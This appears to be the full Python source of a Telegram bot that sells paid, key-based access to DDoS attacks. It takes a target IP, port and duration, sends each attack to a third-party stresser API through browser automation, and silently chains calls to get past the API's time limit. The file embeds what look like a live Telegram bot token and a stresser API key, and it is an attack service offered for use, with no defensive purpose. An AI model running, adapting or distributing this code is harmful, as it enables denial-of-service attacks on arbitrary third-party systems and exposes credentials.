# Telegram DDoS Bot with Browser Automation (Pure Windows)
import telebot
import datetime
import os
import subprocess
import time
import uuid
import threading
import requests
import json
import random
import string

# ------------------ CONFIG ------------------
BOT_TOKEN = '6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk'
ADMIN_IDS = ["6281757332", "15"]
USER_FILE = "users.txt"
LOG_FILE = "bot_activity.log"
KEYS_FILE = "keys.txt"

# Indian Timezone
IST = datetime.timezone(datetime.timedelta(hours=5, minutes=30))

# API Configuration
API_URL = "https://satellitestress.st/api/v1/attack/start?key=sk_live_2003892d0f07f1bf168dcf0f3e71f1873de9b2a705&host={}&port={}&time={}&method=UDP-BIG"

# Attack Chaining Configuration (Hidden - No user visible changes)
MAX_API_DURATION = 240  # Max per API call
CHAIN_TRIGGER = 230  # Start next attack at 230 seconds

# Edge browser path
BROWSER_PATH = "C:\\Program Files\\Microsoft Edge\\Application\\msedge.exe"

# Store active attack windows
active_attacks = {}
user_last_attack = {}
user_approval_expiry = {}
keys = {}

bot = telebot.TeleBot(BOT_TOKEN)

# ------------------ USER MANAGEMENT ------------------
def read_users():
    try:
        with open(USER_FILE, "r") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        return []

def save_users(users_list):
    with open(USER_FILE, "w") as f:
        for uid in users_list:
            f.write(f"{uid}\n")

allowed_user_ids = read_users()

def read_keys():
    try:
        with open(KEYS_FILE, "r") as file:
            for line in file.readlines():
                line = line.strip()
                if not line:
                    continue
                parts = line.split(' ')
                if len(parts) >= 2:
                    key = parts[0]
                    duration_days = int(parts[1])
                    keys[key] = {
                        "duration_days": duration_days,
                        "user": None,
                        "username": None,
                        "redeemed_at": None,
                        "expiration": None
                    }
                    
                    if len(parts) >= 5:
                        keys[key]["user"] = parts[2]
                        keys[key]["username"] = parts[3]
                        keys[key]["redeemed_at"] = datetime.datetime.strptime(parts[4], "%Y-%m-%d %H:%M:%S")
                        keys[key]["expiration"] = datetime.datetime.strptime(parts[5], "%Y-%m-%d %H:%M:%S")
    except FileNotFoundError:
        pass
    except Exception as e:
        print(f"Error reading keys: {e}")

def update_keys_file():
    try:
        with open(KEYS_FILE, "w") as file:
            for key, value in keys.items():
                if value["user"] is None:
                    file.write(f"{key} {value['duration_days']}\n")
                else:
                    file.write(f"{key} {value['duration_days']} {value['user']} {value['username']} {value['redeemed_at'].strftime('%Y-%m-%d %H:%M:%S')} {value['expiration'].strftime('%Y-%m-%d %H:%M:%S')}\n")
    except Exception as e:
        print(f"Error updating keys file: {e}")

def set_approval_expiry(user_id, duration, unit):
    now = datetime.datetime.now()
    unit = unit.lower()
    if unit in ['hour', 'hours']:
        expiry = now + datetime.timedelta(hours=duration)
    elif unit in ['day', 'days']:
        expiry = now + datetime.timedelta(days=duration)
    elif unit in ['week', 'weeks']:
        expiry = now + datetime.timedelta(weeks=duration)
    elif unit in ['month', 'months']:
        expiry = now + datetime.timedelta(days=30*duration)
    else:
        return False
    user_approval_expiry[user_id] = expiry
    return True

def get_remaining_approval_time(user_id):
    expiry = user_approval_expiry.get(user_id)
    if not expiry:
        return "Not approved"
    remaining = expiry - datetime.datetime.now()
    if remaining.total_seconds() <= 0:
        return "Expired"
    days = remaining.days
    hours = remaining.seconds // 3600
    minutes = (remaining.seconds % 3600) // 60
    return f"{days}d {hours}h {minutes}m"

def is_user_expired(user_id):
    expiry = user_approval_expiry.get(user_id)
    if not expiry:
        return True
    return datetime.datetime.now() > expiry

def remove_expired_users():
    users_to_remove = []
    for user_id in allowed_user_ids:
        if is_user_expired(user_id):
            users_to_remove.append(user_id)
    
    for user_id in users_to_remove:
        allowed_user_ids.remove(user_id)
        if user_id in user_approval_expiry:
            del user_approval_expiry[user_id]
    
    if users_to_remove:
        save_users(allowed_user_ids)
        print(f"Removed {len(users_to_remove)} expired users")
    
    return len(users_to_remove)

def log_activity(message):
    with open(LOG_FILE, "a") as f:
        current_ist = datetime.datetime.now(IST)
        f.write(f"[{current_ist.strftime('%Y-%m-%d %H:%M:%S')} IST] {message}\n")

# ------------------ BROWSER ATTACK FUNCTIONS WITH HIDDEN CHAINING ------------------
def launch_browser_attack(target, port, duration, chat_id, attack_id_suffix=""):
    """Opens new Edge window with attack URL"""
    
    url = API_URL.format(target, port, duration)
    attack_id = str(uuid.uuid4())[:8] + attack_id_suffix
    
    cmd = f'start msedge --new-window "{url}"'
    subprocess.Popen(cmd, shell=True)
    
    time.sleep(2)
    
    pid = None
    try:
        result = subprocess.run('tasklist /FI "IMAGENAME eq msedge.exe" /FO CSV', 
                               capture_output=True, text=True, shell=True)
        lines = result.stdout.strip().split('\n')
        if len(lines) > 1:
            last_line = lines[-1]
            parts = last_line.replace('"', '').split(',')
            if len(parts) >= 2:
                pid = parts[1]
    except:
        pass
    
    return {
        'attack_id': attack_id,
        'target': target,
        'port': port,
        'duration': duration,
        'start_time': time.time(),
        'pid': pid,
        'url': url
    }

def close_browser_window(pid=None, target=None):
    """Closes the attack window using taskkill"""
    
    if pid:
        try:
            subprocess.run(f'taskkill /PID {pid} /F', 
                          capture_output=True, shell=True)
        except:
            pass
    
    if target:
        try:
            result = subprocess.run('tasklist /FI "IMAGENAME eq msedge.exe" /V /FO CSV',
                                   capture_output=True, text=True, shell=True)
            lines = result.stdout.strip().split('\n')
            for line in lines:
                if target in line or 'satellitestress' in line:
                    parts = line.replace('"', '').split(',')
                    if len(parts) >= 2:
                        pid = parts[1]
                        subprocess.run(f'taskkill /PID {pid} /F', 
                                     capture_output=True, shell=True)
        except:
            pass

# Background thread to check for expired attacks
def attack_monitor():
    while True:
        current_time = time.time()
        for chat_id, attacks_list in list(active_attacks.items()):
            for attack in attacks_list[:]:
                if current_time - attack['start_time'] >= attack['duration']:
                    close_browser_window(pid=attack.get('pid'), target=attack.get('target'))
                    attacks_list.remove(attack)
            if not attacks_list:
                del active_attacks[chat_id]
        time.sleep(5)

# Background thread to check expired users
def expiry_monitor():
    while True:
        remove_expired_users()
        time.sleep(60)

# Start background threads
threading.Thread(target=attack_monitor, daemon=True).start()
threading.Thread(target=expiry_monitor, daemon=True).start()

# ------------------ COMMANDS ------------------
@bot.message_handler(commands=['start'])
def cmd_start(message):
    welcome_text = (
        "🎉 **Welcome to the DDOS Bot!** 🎉\n\n"
        "You're about to unlock powerful features, but before you can start, you'll need approval from an admin.\n\n"
        "To get started, simply reach out to an admin or the owner to gain access to the bot's full potential.\n\n"
        "🚀 **Excited to get started?** Contact an admin for approval and you'll be ready to go!\n"
        "👉 **Remember, only approved users can access the /help command!*"
    )
    bot.reply_to(message, welcome_text)

@bot.message_handler(commands=['help'])
def cmd_help(message):
    user_id = str(message.chat.id)
    if user_id in allowed_user_ids or user_id in ADMIN_IDS:
        help_text = ("🤖 **Available Commands:**\n\n"
                    "💥 **Attack Commands:**\n"
                    "`/attack <IP> <port> <time>` - Launch attack\n\n"
                    "📊 **Info Commands:**\n"
                    "`/myinfo` - Your account information\n"
                    "`/status` - Check active attack status\n\n"
                    "🔑 **Key Commands:**\n"
                    "`/redeem <key>` - Redeem your access key\n\n"
                    "❓ **Help:**\n"
                    "`/help` - Show this help message\n"
                    "`/start` - Welcome message\n\n"
                    "**Example:**\n"
                    "`/attack 192.168.1.1 80 300`\n\n"
                    "⚠️ **Limits:**\n"
                    "• Max duration: 300 seconds\n"
                    "• Cooldown: 80 seconds\n"
                    "• Method: VIP")
        bot.reply_to(message, help_text, parse_mode='Markdown')
    else:
        help_text = "🔑 You need to redeem a key first!\nUse /redeem <key> to get access."
        bot.reply_to(message, help_text)

@bot.message_handler(commands=['redeem'])
def cmd_redeem(message):
    user_id = str(message.chat.id)
    username = message.from_user.username or message.from_user.first_name
    command = message.text.split()
    
    if len(command) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/redeem <key>`\nExample: `/redeem AbCdEfGhIjKlMnOp`", parse_mode='Markdown')
        return
    
    key = command[1]
    
    if key not in keys:
        bot.reply_to(message, "❌ **Invalid key!** Please check and try again.")
        return
    
    if keys[key]["user"] is not None:
        bot.reply_to(message, "❌ **This key has already been redeemed!**")
        return
    
    if user_id in allowed_user_ids and not is_user_expired(user_id):
        bot.reply_to(message, "❌ **You already have active access!**\nUse `/myinfo` to check your status.")
        return
    
    duration_days = keys[key]["duration_days"]
    redeemed_at = datetime.datetime.now()
    expiration_time = redeemed_at + datetime.timedelta(days=duration_days)
    
    keys[key]["user"] = user_id
    keys[key]["username"] = username
    keys[key]["redeemed_at"] = redeemed_at
    keys[key]["expiration"] = expiration_time
    
    if user_id not in allowed_user_ids:
        allowed_user_ids.append(user_id)
        save_users(allowed_user_ids)
    
    set_approval_expiry(user_id, duration_days, 'days')
    update_keys_file()
    
    # Convert to IST for display
    redeemed_ist = redeemed_at.astimezone(IST)
    expiration_ist = expiration_time.astimezone(IST)
    
    response = (
        f"✅ **Key Redeemed Successfully!**\n\n"
        f"👤 **User:** @{username}\n"
        f"🆔 **ID:** `{user_id}`\n"
        f"📆 **Duration:** {duration_days} days\n"
        f"📅 **Redeemed:** {redeemed_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n"
        f"⏰ **Expires:** {expiration_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
        f"🎉 You now have access to the bot!\n"
        f"Use `/attack <IP> <PORT> <TIME>` to start attacking."
    )
    bot.reply_to(message, response, parse_mode='Markdown')
    log_activity(f"User {user_id} redeemed key {key} for {duration_days} days")

@bot.message_handler(commands=['attack'])
def cmd_attack(message):
    user_id = str(message.chat.id)
    chat_id = str(message.chat.id)
    
    if user_id not in allowed_user_ids and user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Unauthorized Access!** ⛔\n\n"
            "You don't have permission to use this bot.\n\n"
            "🔑 **Get access:**\n"
            "1. Contact an admin to purchase a key\n"
            "2. Use `/redeem <key>` to activate\n\n"
            "💡 Need help? Contact the bot owner.")
        return
    
    if is_user_expired(user_id) and user_id not in ADMIN_IDS:
        bot.reply_to(message, "❌ **Your access has expired!**\n\nPlease purchase a new key from an admin.")
        remove_expired_users()
        return
    
    last_attack = user_last_attack.get(user_id, 0)
    cooldown_time = 80
    time_since_last = time.time() - last_attack
    
    if time_since_last < cooldown_time and user_id not in ADMIN_IDS:
        remaining = int(cooldown_time - time_since_last)
        bot.reply_to(message, f"⏳ **Cooldown Active!**\nPlease wait {remaining} seconds before another attack.")
        return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "⚠️ **Usage:** /attack <HOST> <PORT> <TIME>", parse_mode='Markdown')
        return
    
    target = parts[1]
    try:
        port = int(parts[2])
        duration = int(parts[3])
    except ValueError:
        bot.reply_to(message, "❌ **Error:** Port and time must be numbers!")
        return
    
    if duration < 10:
        bot.reply_to(message, "❌ **Error:** Minimum attack time is 10 seconds.")
        return
    
    if duration > 300:
        bot.reply_to(message, "❌ **Error:** Maximum attack time is 300 seconds.")
        return
    
    if port < 1 or port > 65535:
        bot.reply_to(message, "❌ **Error:** Port must be between 1 and 65535.")
        return
    
    user_last_attack[user_id] = time.time()
    log_activity(f"User {user_id} started attack on {target}:{port} for {duration}s")
    
    confirm_text = (
        f"🚀 **Attack Initiated!** 🚀\n\n"
        f"🎯 **Target:** `{target}`\n"
        f"🔌 **Port:** `{port}`\n"
        f"⏱️ **Duration:** `{duration} seconds`\n"
        f"⚡ **Method:** Attack\n\n"
        f"🌐 Attack in progress...\n"
        f"⏳ Please wait for completion."
    )
    bot.reply_to(message, confirm_text, parse_mode='Markdown')
    
    try:
        if duration <= MAX_API_DURATION:
            attack = launch_browser_attack(target, port, duration, chat_id)
            active_attacks.setdefault(chat_id, []).append(attack)
            time.sleep(duration + 2)
            close_browser_window(pid=attack.get('pid'), target=target)
            if chat_id in active_attacks and attack in active_attacks[chat_id]:
                active_attacks[chat_id].remove(attack)
                if not active_attacks[chat_id]:
                    del active_attacks[chat_id]
            bot.reply_to(message, f"✅ **Attack Completed!**\n\n🎯 Target: {target}:{port}\nDuration: {duration} seconds\n\nAttack finished successfully.")
        else:
            attack_durations = [CHAIN_TRIGGER, duration - CHAIN_TRIGGER]
            attacks_list = []
            
            attack1 = launch_browser_attack(target, port, attack_durations[0], chat_id, "_p1")
            attacks_list.append(attack1)
            active_attacks.setdefault(chat_id, []).append(attack1)
            time.sleep(attack_durations[0])
            close_browser_window(pid=attack1.get('pid'), target=target)
            
            attack2 = launch_browser_attack(target, port, attack_durations[1], chat_id, "_p2")
            attacks_list.append(attack2)
            active_attacks[chat_id].append(attack2)
            time.sleep(attack_durations[1] + 2)
            close_browser_window(pid=attack2.get('pid'), target=target)
            
            for attack in attacks_list:
                if attack in active_attacks.get(chat_id, []):
                    active_attacks[chat_id].remove(attack)
            if chat_id in active_attacks and not active_attacks[chat_id]:
                del active_attacks[chat_id]
            
            bot.reply_to(message, f"✅ **Attack Completed!**\n\n🎯 Target: {target}:{port}\nDuration: {duration} seconds\n\nAttack finished successfully.")
        
        log_activity(f"Attack completed for user {user_id} on {target}:{port}")
        
    except Exception as e:
        error_msg = f"❌ **Error:** {str(e)}\n\nPlease try again or contact support."
        bot.reply_to(message, error_msg)
        log_activity(f"Error for user {user_id}: {e}")
        
        if chat_id in active_attacks:
            for attack in active_attacks.get(chat_id, []):
                close_browser_window(pid=attack.get('pid'), target=attack.get('target'))
            del active_attacks[chat_id]

@bot.message_handler(commands=['status'])
def cmd_status(message):
    chat_id = str(message.chat.id)
    
    if chat_id in active_attacks and active_attacks[chat_id]:
        total_remaining = 0
        for attack in active_attacks[chat_id]:
            elapsed = time.time() - attack['start_time']
            remaining = attack['duration'] - elapsed
            if remaining > 0:
                total_remaining += remaining
        
        if total_remaining > 0:
            status_text = (
                f"⚔️ **Active Attack Status** ⚔️\n\n"
                f"🎯 **Target:** `{active_attacks[chat_id][0]['target']}:{active_attacks[chat_id][0]['port']}`\n"
                f"⏳ **Remaining:** {int(total_remaining)} seconds\n\n"
                f"🟢 Attack is running..."
            )
        else:
            status_text = "⚠️ Attack duration completed, closing window..."
            for attack in active_attacks[chat_id]:
                close_browser_window(pid=attack.get('pid'), target=attack.get('target'))
            del active_attacks[chat_id]
    else:
        status_text = "📭 **No active attack**\n\nUse `/attack <HOST> <PORT> <TIME>` to start a new attack."
    
    bot.reply_to(message, status_text, parse_mode='Markdown')

@bot.message_handler(commands=['myinfo'])
def cmd_myinfo(message):
    user_id = str(message.chat.id)
    username = message.from_user.username or message.from_user.first_name
    
    current_ist = datetime.datetime.now(IST)
    
    user_key = None
    expiration_time = None
    duration_days = None
    redeemed_at = None
    
    for key, value in keys.items():
        if value.get("user") == user_id:
            user_key = key
            expiration_time = value.get("expiration")
            duration_days = value.get("duration_days")
            redeemed_at = value.get("redeemed_at")
            break
    
    if user_id in ADMIN_IDS:
        info_text = (
            f"🔑 **Admin Account**\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **ID:** `{user_id}`\n"
            f"👑 **Role:** Administrator\n"
            f"✅ **Status:** Full Access\n"
            f"🕐 **Server Time:** {current_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
            f"📋 Use `/admin` for admin commands."
        )
        bot.reply_to(message, info_text, parse_mode='Markdown')
        return
    
    if user_id in allowed_user_ids and expiration_time and not is_user_expired(user_id):
        remaining = get_remaining_approval_time(user_id)
        
        if redeemed_at:
            if isinstance(redeemed_at, str):
                redeemed_at = datetime.datetime.strptime(redeemed_at, "%Y-%m-%d %H:%M:%S")
            if redeemed_at.tzinfo is None:
                redeemed_at = redeemed_at.replace(tzinfo=IST)
            redeemed_str = redeemed_at.strftime('%d-%m-%Y %I:%M:%S %p')
        else:
            redeemed_str = "N/A"
        
        if expiration_time:
            if isinstance(expiration_time, str):
                expiration_time = datetime.datetime.strptime(expiration_time, "%Y-%m-%d %H:%M:%S")
            if expiration_time.tzinfo is None:
                expiration_time = expiration_time.replace(tzinfo=IST)
            expiration_str = expiration_time.strftime('%d-%m-%Y %I:%M:%S %p')
        else:
            expiration_str = "N/A"
        
        if user_key:
            key_display = user_key[:8] + "..."
        else:
            key_display = "Unknown"
        
        info_text = (
            f"🔑 **Your Account Information**\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"🗝️ **Key:** `{key_display}`\n"
            f"📆 **Duration:** {duration_days} days\n"
            f"📅 **Redeemed:** {redeemed_str} IST\n"
            f"⏰ **Expires:** {expiration_str} IST\n"
            f"⏳ **Time Left:** {remaining}\n"
            f"✅ **Status:** Active\n"
            f"🕐 **Server Time:** {current_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
            f"💡 Use `/attack <IP> <PORT> <TIME>` to start attacking."
        )
    elif user_id in allowed_user_ids and expiration_time and is_user_expired(user_id):
        if expiration_time:
            if isinstance(expiration_time, str):
                expiration_time = datetime.datetime.strptime(expiration_time, "%Y-%m-%d %H:%M:%S")
            if expiration_time.tzinfo is None:
                expiration_time = expiration_time.replace(tzinfo=IST)
            expiration_str = expiration_time.strftime('%d-%m-%Y %I:%M:%S %p')
        else:
            expiration_str = "Unknown"
        
        info_text = (
            f"❌ **Access Expired!**\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **ID:** `{user_id}`\n"
            f"⏰ **Expired on:** {expiration_str} IST\n"
            f"🕐 **Server Time:** {current_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
            f"🔑 **Renew Access:**\n"
            f"1. Contact an admin to purchase a new key\n"
            f"2. Use `/redeem <key>` to activate"
        )
    else:
        info_text = (
            f"❌ **No Active Access**\n\n"
            f"👤 **User:** @{username}\n"
            f"🆔 **ID:** `{user_id}`\n"
            f"📅 **Status:** Not Approved\n"
            f"🕐 **Server Time:** {current_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
            f"🔑 **Get Access:**\n"
            f"1. Contact an admin to purchase a key\n"
            f"2. Use `/redeem <key>` to activate"
        )
    
    bot.reply_to(message, info_text, parse_mode='Markdown')

# ------------------ ADMIN COMMANDS ------------------
@bot.message_handler(commands=['admin'])
def cmd_admin(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    admin_text = (
        "👑 **Admin Commands** 👑\n\n"
        "🔑 **Key Management:**\n"
        "• `/genkey <days>` - Generate new key\n"
        "• `/allkeys` - List all keys\n"
        "• `/blockkey <key>` - Block a key\n\n"
        "👥 **User Management:**\n"
        "• `/allusers` - List all users\n"
        "• `/removeuser <user_id>` - Remove user\n"
        "• `/stopattack <user_id>` - Stop user's attack\n\n"
        "📢 **Broadcast:**\n"
        "• `/broadcast <message>` - Send to all users\n\n"
        "📊 **System:**\n"
        "• `/stats` - Bot statistics\n"
        "• `/logs` - View activity logs"
    )
    bot.reply_to(message, admin_text)

@bot.message_handler(commands=['genkey'])
def cmd_genkey(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/genkey <days>`\nExample: `/genkey 7` (7-day key)", parse_mode='Markdown')
        return
    
    try:
        days = int(parts[1])
        if days <= 0 or days > 365:
            bot.reply_to(message, "❌ Days must be between 1 and 365")
            return
    except ValueError:
        bot.reply_to(message, "❌ Please enter a valid number of days")
        return
    
    key = ''.join(random.choices(string.ascii_letters + string.digits, k=16))
    
    keys[key] = {
        "duration_days": days,
        "user": None,
        "username": None,
        "redeemed_at": None,
        "expiration": None
    }
    
    update_keys_file()
    
    response = (
        f"✅ **Key Generated Successfully!**\n\n"
        f"🔑 **Key:** `{key}`\n"
        f"📆 **Duration:** {days} days\n"
        f"🔄 **Status:** Unredeemed\n\n"
        f"📝 **Share with user:** `/redeem {key}`"
    )
    bot.reply_to(message, response, parse_mode='Markdown')
    log_activity(f"Admin {user_id} generated key {key} for {days} days")

@bot.message_handler(commands=['allkeys'])
def cmd_allkeys(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    if not keys:
        bot.reply_to(message, "📭 No keys have been generated yet.\nUse `/genkey <days>` to create one.")
        return
    
    response = "🗝️ **All Keys:**\n\n"
    unredeemed = 0
    active = 0
    
    for key, value in keys.items():
        if value["user"] is None:
            response += f"🔓 `{key}` | {value['duration_days']} days | Unredeemed\n"
            unredeemed += 1
        else:
            expiry = value["expiration"]
            if expiry:
                if isinstance(expiry, str):
                    expiry = datetime.datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S")
                expiry_ist = expiry.replace(tzinfo=IST) if expiry.tzinfo is None else expiry.astimezone(IST)
                status = "✅ Active" if expiry > datetime.datetime.now() else "❌ Expired"
                response += f"🔒 `{key}` | User: {value['username']} | Expires: {expiry_ist.strftime('%d-%m-%Y %I:%M:%S %p')} | {status}\n"
            else:
                response += f"🔒 `{key}` | User: {value['username']} | No expiry\n"
            active += 1
    
    response += f"\n📊 **Summary:**\n• Total: {len(keys)}\n• Unredeemed: {unredeemed}\n• Active/Used: {active}"
    
    if len(response) > 4000:
        for i in range(0, len(response), 4000):
            bot.reply_to(message, response[i:i+4000])
    else:
        bot.reply_to(message, response)

@bot.message_handler(commands=['blockkey'])
def cmd_blockkey(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/blockkey <key>`")
        return
    
    key_to_block = parts[1]
    
    if key_to_block not in keys:
        bot.reply_to(message, "❌ Key not found!")
        return
    
    blocked_user = keys[key_to_block]["user"]
    blocked_username = keys[key_to_block]["username"]
    
    if blocked_user:
        if blocked_user in allowed_user_ids:
            allowed_user_ids.remove(blocked_user)
            save_users(allowed_user_ids)
        
        try:
            bot.send_message(int(blocked_user), "❌ **Your access has been revoked by an admin!**")
        except:
            pass
        
        response = f"✅ **Key blocked and user removed!**\n\n👤 User: @{blocked_username}\n🆔 ID: `{blocked_user}`\n🗝️ Key: `{key_to_block}`"
    else:
        response = f"✅ **Unredeemed key blocked!**\n\n🗝️ Key: `{key_to_block}`"
    
    del keys[key_to_block]
    update_keys_file()
    
    bot.reply_to(message, response, parse_mode='Markdown')
    log_activity(f"Admin {user_id} blocked key {key_to_block}")

@bot.message_handler(commands=['allusers'])
def cmd_allusers(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    if not allowed_user_ids:
        bot.reply_to(message, "📭 No users found.")
        return
    
    response = "👥 **All Users:**\n\n"
    active_count = 0
    
    for uid in allowed_user_ids:
        key_info = None
        for key, value in keys.items():
            if value["user"] == uid:
                key_info = value
                break
        
        if key_info and key_info["expiration"]:
            expiry = key_info["expiration"]
            if isinstance(expiry, str):
                expiry = datetime.datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S")
            if expiry > datetime.datetime.now():
                expiry_ist = expiry.replace(tzinfo=IST)
                response += f"✅ `{uid}` | Expires: {expiry_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n"
                active_count += 1
            else:
                response += f"❌ `{uid}` | Expired\n"
        else:
            response += f"❌ `{uid}` | No key / Expired\n"
    
    response += f"\n📊 **Total:** {len(allowed_user_ids)} users\n✅ **Active:** {active_count}"
    
    if len(response) > 4000:
        for i in range(0, len(response), 4000):
            bot.reply_to(message, response[i:i+4000])
    else:
        bot.reply_to(message, response)

@bot.message_handler(commands=['removeuser'])
def cmd_removeuser(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/removeuser <user_id>`")
        return
    
    user_to_remove = parts[1]
    
    if user_to_remove not in allowed_user_ids:
        bot.reply_to(message, "❌ User not found!")
        return
    
    allowed_user_ids.remove(user_to_remove)
    save_users(allowed_user_ids)
    
    for key, value in list(keys.items()):
        if value["user"] == user_to_remove:
            del keys[key]
    
    update_keys_file()
    
    try:
        bot.send_message(int(user_to_remove), "❌ **Your access has been removed by an admin!**")
    except:
        pass
    
    bot.reply_to(message, f"✅ User `{user_to_remove}` has been removed!")
    log_activity(f"Admin {user_id} removed user {user_to_remove}")

@bot.message_handler(commands=['stopattack'])
def cmd_stopattack(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/stopattack <user_id>`")
        return
    
    target_user = parts[1]
    
    if target_user in active_attacks:
        for attack in active_attacks[target_user]:
            close_browser_window(pid=attack.get('pid'), target=attack.get('target'))
        del active_attacks[target_user]
        bot.reply_to(message, f"✅ Attack stopped for user `{target_user}`")
        
        try:
            bot.send_message(int(target_user), "🛑 **Your attack was stopped by an admin!**")
        except:
            pass
    else:
        bot.reply_to(message, f"❌ No active attack found for user `{target_user}`")

@bot.message_handler(commands=['MSG'])
def cmd_MSG(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    parts = message.text.split(maxsplit=1)
    if len(parts) != 2:
        bot.reply_to(message, "⚠️ **Usage:** `/broadcast <message>`")
        return
    
    broadcast_msg = parts[1]
    success = 0
    failed = 0
    
    for uid in allowed_user_ids:
        try:
            bot.send_message(int(uid), f"📢 **Broadcast from Admin:**\n\n{broadcast_msg}")
            success += 1
            time.sleep(0.1)
        except:
            failed += 1
    
    response = f"✅ **Broadcast Sent!**\n\n📨 Delivered: {success} users\n❌ Failed: {failed} users\n📊 Total: {len(allowed_user_ids)} users"
    bot.reply_to(message, response)
    log_activity(f"Admin {user_id} sent broadcast to {success} users")

@bot.message_handler(commands=['stats'])
def cmd_stats(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    current_ist = datetime.datetime.now(IST)
    active_attacks_count = len(active_attacks)
    total_keys = len(keys)
    unredeemed_keys = sum(1 for k in keys.values() if k["user"] is None)
    
    stats_text = (
        "📊 **Bot Statistics**\n\n"
        f"👥 **Total Users:** {len(allowed_user_ids)}\n"
        f"🔑 **Total Keys:** {total_keys}\n"
        f"🆕 **Unredeemed Keys:** {unredeemed_keys}\n"
        f"⚔️ **Active Attacks:** {active_attacks_count}\n"
        f"📅 **Server Time:** {current_ist.strftime('%d-%m-%Y %I:%M:%S %p')} IST\n\n"
        f"✅ **Bot Status:** Online\n"
        f"🌐 **Browser:** Microsoft Edge\n"
        f"⚡ **METHOD:** VIP (Chained for >300s)"
    )
    bot.reply_to(message, stats_text)

@bot.message_handler(commands=['logs'])
def cmd_logs(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ **Admin access only!**")
        return
    
    try:
        if os.path.exists(LOG_FILE):
            with open(LOG_FILE, "r") as f:
                lines = f.readlines()
                last_lines = lines[-30:] if len(lines) > 30 else lines
                
                if last_lines:
                    response = "📜 **Recent Activity Logs:**\n\n```\n"
                    for line in last_lines:
                        response += line
                    response += "```"
                    
                    if len(response) > 4000:
                        response = response[:4000] + "\n... [Truncated]"
                    
                    bot.reply_to(message, response, parse_mode='Markdown')
                else:
                    bot.reply_to(message, "📭 No logs available.")
        else:
            bot.reply_to(message, "📭 Log file not found.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error reading logs: {e}")

# ------------------ MAIN RUN ------------------
if __name__ == "__main__":
    read_keys()
    print("🤖 Bot Started with Browser Automation")
    print(f"📍 Browser: Microsoft Edge")
    print(f"👑 Admin ID: {ADMIN_IDS}")
    print(f"👥 Users loaded: {len(allowed_user_ids)}")
    print(f"🔑 Keys loaded: {len(keys)}")
    print(f"🕐 Timezone: Indian Standard Time (IST)")
    print("✅ Attack monitor thread started")
    print("✅ Expiry monitor thread started")
    print("=" * 50)
    
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)